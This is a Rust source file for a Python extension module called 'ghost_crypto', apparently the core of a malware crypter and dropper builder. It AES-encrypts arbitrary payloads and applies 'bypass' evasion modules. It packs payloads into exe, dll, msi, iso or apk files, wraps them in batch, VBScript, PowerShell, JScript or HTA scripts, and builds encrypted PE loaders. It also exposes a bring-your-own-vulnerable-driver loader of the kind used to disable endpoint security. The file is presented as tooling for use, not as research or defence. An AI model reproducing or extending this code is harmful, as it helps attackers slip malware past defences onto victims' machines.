use aes::Aes256;
use cbc::{Decryptor, Encryptor};
use cipher::{block_padding::Pkcs7, BlockDecryptMut, BlockEncryptMut, KeyIvInit};
use pyo3::prelude::*;
use rand::Rng;
use sha2::{Digest, Sha256};
use uuid::Uuid;

mod bypasses;
mod driver;
mod formats;
mod packer;
mod utils;

// ================== UUID & Key Generation ==================

#[pyfunction]
fn build_uuid() -> String {
    Uuid::new_v4().to_string()
}

#[pyfunction]
fn generate_key() -> String {
    let key: [u8; 32] = rand::thread_rng().gen();
    hex::encode(key)
}

// ================== Hashing ==================

#[pyfunction]
fn hash_payload(data: Vec<u8>) -> String {
    let mut hasher = Sha256::new();
    hasher.update(&data);
    format!("{:x}", hasher.finalize())
}

// ================== AES-256-CBC Encryption ==================

#[pyfunction]
fn encrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    let key = hex::decode(key_hex)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    if key.len() != 32 {
        return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>(
            "Key must be 32 bytes",
        ));
    }

    let iv: [u8; 16] = rand::thread_rng().gen();
    
    let encryptor = Encryptor::<Aes256>::new_from_slices(&key, &iv)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    let mut enc_buf = vec![0u8; data.len() + 16];
    let ct_slice = encryptor
        .encrypt_padded_b2b_mut::<Pkcs7>(&data, &mut enc_buf)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    let mut out = Vec::with_capacity(16 + ct_slice.len());
    out.extend_from_slice(&iv);       // First 16 bytes = IV
    out.extend_from_slice(ct_slice);  // Rest = Ciphertext

    Ok(out)
}

// ================== AES-256-CBC Decryption ==================

#[pyfunction]
fn decrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    if data.len() < 16 {
        return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>(
            "Ciphertext too short",
        ));
    }

    let key = hex::decode(key_hex)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    if key.len() != 32 {
        return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>(
            "Key must be 32 bytes",
        ));
    }

    let iv = &data[0..16];
    let ciphertext = &data[16..];

    let decryptor = Decryptor::<Aes256>::new_from_slices(&key, iv)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    // PKCS7 will remove padding on successful decrypt
    let mut dec_buf = vec![0u8; ciphertext.len()];
    let pt_slice = decryptor
        .decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut dec_buf)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    Ok(pt_slice.to_vec())
}

// ================== Main Protector Pipeline ==================

#[pyfunction]
fn run_protector(payload: Vec<u8>, config: &str) -> PyResult<Vec<u8>> {
    let opt: serde_json::Value = serde_json::from_str(config)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    let bypass_opts = opt["bypasses"].clone();
    let format_str = opt["format"].as_str().unwrap_or("");
    
    // NEW: Extract msi_install flag (defaults to false for backwards compatibility)
    let msi_install = opt["msi_install"].as_bool().unwrap_or(false);

    // Step 1: Apply bypass markers
    let p1 = bypasses::apply_all(payload, &bypass_opts)?;

    // Step 2: Format packing (returns binary data)
    let p2 = match format_str {
        "exe" => packer::pack_exe(p1.clone()),
        "dll" => packer::pack_dll(p1.clone()),
        "msi" => packer::pack_msi(p1.clone()),
        "iso" => packer::pack_iso(p1.clone(), None),
        "apk" => packer::pack_apk(p1.clone()),
        _ => Ok(p1),
    }?;

    // Step 3: Script wrappers
    match format_str {
        "bat" | "vbs" | "ps1" | "js" | "hta" => {
            // PASSING THE FLAG NOW
            let script = formats::wrap(p2, format_str, msi_install)?;
            Ok(script.into_bytes())
        }
        _ => Ok(p2),
    }
}

// ================== Driver Loading ==================

#[pyfunction]
fn load_driver(path: &str) -> bool {
    driver::load_byovd(path).unwrap_or(false)
}

// ================== EXE Loader Builder (Phase 2) ==================

#[pyfunction]
fn build_exe(template_path: &str, payload: Vec<u8>, config: &str) -> PyResult<(Vec<u8>, String)> {
    let opt: serde_json::Value = serde_json::from_str(config)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;
    let bypass_opts = opt["bypasses"].clone();

    // Step 1: Apply bypass markers
    let p1 = bypasses::apply_all(payload, &bypass_opts)?;

    // Step 2: Encrypt with fresh key
    let key_hex = generate_key();
    let encrypted = encrypt_payload(p1, &key_hex)?;

    // Step 3: Read loader template (PE stub)
    let template = std::fs::read(template_path)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyIOError, _>(e.to_string()))?;

    // Step 4: Pack loader + encrypted payload
    let artifact = packer::pack_exe_loader(template, &key_hex, encrypted)?;

    Ok((artifact, key_hex))
}

// ================== Module Registration ==================

#[pymodule]
fn ghost_crypto(_py: Python<'_>, m: &PyModule) -> PyResult<()> {
    m.add_function(wrap_pyfunction!(build_uuid, m)?)?;
    m.add_function(wrap_pyfunction!(generate_key, m)?)?;
    m.add_function(wrap_pyfunction!(hash_payload, m)?)?;
    m.add_function(wrap_pyfunction!(encrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(decrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(run_protector, m)?)?;
    m.add_function(wrap_pyfunction!(load_driver, m)?)?;
    m.add_function(wrap_pyfunction!(build_exe, m)?)?;
    Ok(())
}
